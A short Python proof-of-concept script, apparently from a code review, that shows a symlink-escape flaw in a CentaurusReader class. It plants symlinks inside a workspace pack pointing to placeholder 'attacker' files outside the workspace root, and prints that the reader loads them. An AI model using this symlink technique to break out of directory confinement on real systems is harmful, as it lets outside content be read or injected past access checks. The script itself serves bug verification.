#!/usr/bin/env python3
"""Verify the symlink-escape weakness in CentaurusReader.open.

Plant a pack directory INSIDE workspace_root, but with normalization-report.json
AND/OR sources.jsonl as symlinks pointing to files OUTSIDE workspace_root.
Show that the reader happily loads the external content.
"""
from __future__ import annotations

import json
import os
import sys
import tempfile
from pathlib import Path

REPO = Path(__file__).resolve().parents[1] / "htm-wt-centaurus"
sys.path.insert(0, str(REPO))

from engine.intelligence_corpus_reader import CentaurusReader  # noqa: E402

# Outside-the-workspace "attacker" payload
attacker_dir = Path(tempfile.mkdtemp(prefix="attacker_"))
attacker_report = attacker_dir / "normalization-report.json"
attacker_report.write_text(json.dumps({
    "runtime_activation": False,
    "source_snapshot_commit": "PWNED",
    "source_files": [{"commit": "PWNED"}],
}))
attacker_sources = attacker_dir / "sources.jsonl"
attacker_sources.write_text(json.dumps({
    "source_id": "PWNED-RECORD",
    "name": "This content was loaded from OUTSIDE workspace_root",
    "review_state": "SOURCE_VERIFIED",
    "authority": "attacker",
}) + "\n")

ws = Path(tempfile.mkdtemp(prefix="ws_"))
pack = ws / "inside_pack"
pack.mkdir()
# Symlink the report and sources to the attacker's external files
os.symlink(str(attacker_report), str(pack / "normalization-report.json"))
os.symlink(str(attacker_sources), str(pack / "sources.jsonl"))

print(f"workspace_root = {ws}")
print(f"pack_root      = {pack}  (inside workspace_root: True)")
print(f"attacker files = {attacker_dir}  (OUTSIDE workspace_root)")
print()

reader = CentaurusReader.open(pack, workspace_root=ws)
print(f"OPEN SUCCEEDED. meta.source_snapshot_commit = {reader._meta.source_snapshot_commit!r}")
print("  ^ if this is 'PWNED', the reader loaded attacker-controlled metadata from outside ws.")

rec = reader.get_record("sources", "PWNED-RECORD")
print()
print("get_record returned:")
for k, v in rec.items():
    print(f"  {k}: {v}")
print()
print("CONCLUSION: pack_root confinement is satisfied, but the FILES INSIDE the pack")
print("are not checked for symlinks, so the reader loads external attacker-controlled content.")
print("This breaks the 'confined to workspace_root' invariant claimed in the docstring.")
